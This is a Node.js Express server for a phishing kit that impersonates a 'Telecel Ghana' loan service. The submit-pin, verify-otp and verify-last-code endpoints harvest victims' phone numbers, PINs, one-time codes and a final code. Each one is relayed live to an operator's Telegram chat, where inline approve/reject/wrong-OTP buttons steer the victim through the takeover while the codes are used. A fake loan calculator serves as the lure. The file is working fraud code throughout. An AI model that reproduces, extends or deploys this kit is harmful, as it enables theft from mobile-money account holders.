const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const applications = new Map();

app.use(express.static(__dirname));
app.use(express.json());

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true });
});

function calcLoan(principal, months) {
  const r = 0.15 / 12;
  const f = Math.pow(1 + r, months);
  const monthlyInstallment = Math.round(((principal * r * f) / (f - 1)) * 100) / 100;
  const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
  const interest = Math.max(0, Math.round((totalRepayment - principal) * 100) / 100);
  return { monthlyInstallment, totalRepayment, interest };
}

function formatTelegramTime(dateObj = new Date()) {
  const m = String(dateObj.getMonth() + 1);
  const d = String(dateObj.getDate());
  const y = String(dateObj.getFullYear());
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${m}/${d}/${y}, ${timeStr}`;
}

function formatShortTime(dateObj = new Date()) {
  return dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
}

async function tg(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    return await res.json();
  } catch (_) {
    return null;
  }
}

async function notifyAdmin(text, keyboard) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;
  return await tg("sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

async function removeButtons(cb, updatedText) {
  if (!cb || !cb.message) return;
  await tg("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: updatedText,
    reply_markup: { inline_keyboard: [] }
  });
}

function buildLoginAttemptMessage(rec) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "📱 TELECEL GHANA - LOGIN ATTEMPT",
    "",
    "🆕 NEW USER",
    `🇬🇭 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔢 PIN: ${rec.pinCode}`,
    `💵 Amount: GHS ${rec.principal}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ User waiting for approval",
    "⏳ Timeout: 5 minutes"
  ].join("\n");
}

function buildLoginApprovedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "✅ LOGIN APPROVED",
    "",
    "🆕 NEW USER",
    `🇬🇭 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔐 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "✅ Status: Approved",
    "➡️ Next: 5-Digit OTP",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildLoginRejectedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "❌ LOGIN REJECTED",
    "",
    "🆕 NEW USER",
    `🇬🇭 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔐 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "🚫 Status: Rejected / Invalid Credentials",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildFiveOtpMessage(rec, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "🔐 TELECEL GHANA - 5-DIGIT OTP",
    "",
    "🆕 NEW USER - OTP VERIFICATION",
    `🇬🇭 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔢 5-Digit OTP: ${otpCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ Approve to allow Last Code, or Reject:"
  ].join("\n");
}

function buildLastCodeMessage(rec, lastCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "🏁 TELECEL GHANA - LAST CODE",
    "",
    "🆕 NEW USER - FINAL CODE",
    `🇬🇭 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔑 Last Code: ${lastCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ Final Approval or Rejection:"
  ].join("\n");
}

const fiveOtpKeyboard = (refId) => [
  [
    { text: "✅ Correct (Last Code)", callback_data: `otp_last_code:${refId}` },
    { text: "❌ Reject", callback_data: `otp_reject:${refId}` }
  ],
  [
    { text: "🔄 Wrong OTP", callback_data: `otp_wrong:${refId}` }
  ]
];

const lastCodeKeyboard = (refId) => [
  [
    { text: "✅ Approve", callback_data: `final_approve:${refId}` },
    { text: "❌ Reject", callback_data: `final_reject:${refId}` }
  ]
];

let lastUpdateId = 0;
async function pollTelegram() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await tg("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;
        const [action, refId] = cb.data.split(":");
        const rec = applications.get(refId);
        if (!rec) continue;

        if (action === "approve") rec.status = "OTP_REQUIRED";
        else if (action === "reject_login") rec.status = "REJECTED";
        else if (action === "otp_last_code") rec.status = "LAST_CODE_REQUIRED";
        else if (action === "otp_wrong") rec.status = "OTP_WRONG";
        else if (action === "otp_reject") rec.status = "REJECTED";
        else if (action === "final_approve") rec.status = "COMPLETED";
        else if (action === "final_reject") rec.status = "REJECTED";

        await tg("answerCallbackQuery", { callback_query_id: cb.id, text: "Updated" });

        if (cb.message && action === "approve") {
          await removeButtons(cb, buildLoginApprovedMessage(rec));
        } else if (cb.message && action === "reject_login") {
          await removeButtons(cb, buildLoginRejectedMessage(rec));
        } else if (cb.message && action === "otp_last_code") {
          await removeButtons(cb, `${cb.message.text}\n\n✅ OTP Approved -> User entering Last Code`);
        } else if (cb.message && action === "otp_wrong") {
          await removeButtons(cb, `${cb.message.text}\n\n🔄 Wrong OTP -> Waiting for new 5-digit OTP`);
        } else if (cb.message && action === "otp_reject") {
          await removeButtons(cb, `${cb.message.text}\n\n🚫 Rejected`);
        } else if (cb.message && action === "final_approve") {
          await removeButtons(cb, `${cb.message.text}\n\n✅ Final Approved`);
        } else if (cb.message && action === "final_reject") {
          await removeButtons(cb, `${cb.message.text}\n\n🚫 Final Rejected`);
        }
      }
    }
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  const b = req.body || {};
  const principal = Number(b.principal);
  const months = Number(b.months);
  if (Number.isNaN(principal) || principal < 50 || principal > 25000) {
    return res.status(400).json({ ok: false, error: "Invalid loan amount." });
  }
  const calc = calcLoan(principal, months || 6);
  const referenceId = `TLC-${Date.now()}`;
  const rec = {
    referenceId,
    countyName: String(b.countyName || "Ghana"),
    countyCode: String(b.countyCode || "+233"),
    phoneNumber: String(b.phoneNumber || ""),
    loanPurpose: String(b.loanPurpose || "Personal"),
    monthlyIncome: Number(b.monthlyIncome || 0),
    pinCode: String(b.pinCode || ""),
    principal,
    months: months || 6,
    ...calc,
    status: "PENDING_ADMIN"
  };
  applications.set(referenceId, rec);

  await notifyAdmin(buildLoginAttemptMessage(rec), [
    [
      { text: "✅ Approve", callback_data: `approve:${referenceId}` },
      { text: "❌ Reject", callback_data: `reject_login:${referenceId}` }
    ]
  ]);

  return res.status(201).json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devApproveUrl: `/api/admin/action/approve/${referenceId}`,
    devRejectUrl: `/api/admin/action/reject_login/${referenceId}`,
    devOtpCode: "12345"
  });
});

app.get("/api/status/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Not found" });
  return res.json({ ok: true, referenceId: rec.referenceId, status: rec.status });
});

app.get("/api/admin/action/:action/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).send("Not found");
  const map = {
    approve: "OTP_REQUIRED",
    reject_login: "REJECTED",
    otp_last_code: "LAST_CODE_REQUIRED",
    otp_wrong: "OTP_WRONG",
    otp_reject: "REJECTED",
    final_approve: "COMPLETED",
    final_reject: "REJECTED"
  };
  if (map[req.params.action]) rec.status = map[req.params.action];
  return res.send(`Status: ${rec.status}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });
  if (!/^\d{5}$/.test(String(otp || "").trim())) {
    return res.status(400).json({ ok: false, error: "Enter a 5-digit OTP." });
  }
  rec.otp5 = String(otp).trim();
  rec.status = "OTP_PENDING_ADMIN";
  await notifyAdmin(buildFiveOtpMessage(rec, rec.otp5), fiveOtpKeyboard(referenceId));
  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtpLastCodeUrl: `/api/admin/action/otp_last_code/${referenceId}`,
    devOtpWrongUrl: `/api/admin/action/otp_wrong/${referenceId}`,
    devOtpRejectUrl: `/api/admin/action/otp_reject/${referenceId}`
  });
});

app.post("/api/verify-last-code", async (req, res) => {
  const { referenceId, lastCode } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });
  if (!/^\d{4,6}$/.test(String(lastCode || "").trim())) {
    return res.status(400).json({ ok: false, error: "Enter the last code (4 to 6 digits)." });
  }
  rec.lastCode = String(lastCode).trim();
  rec.status = "LAST_CODE_PENDING_ADMIN";
  await notifyAdmin(buildLastCodeMessage(rec, rec.lastCode), lastCodeKeyboard(referenceId));
  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devFinalApproveUrl: `/api/admin/action/final_approve/${referenceId}`,
    devFinalRejectUrl: `/api/admin/action/final_reject/${referenceId}`
  });
});

app.listen(PORT, () => {
  console.log(`Server running on ${PORT}`);
  pollTelegram();
});
    
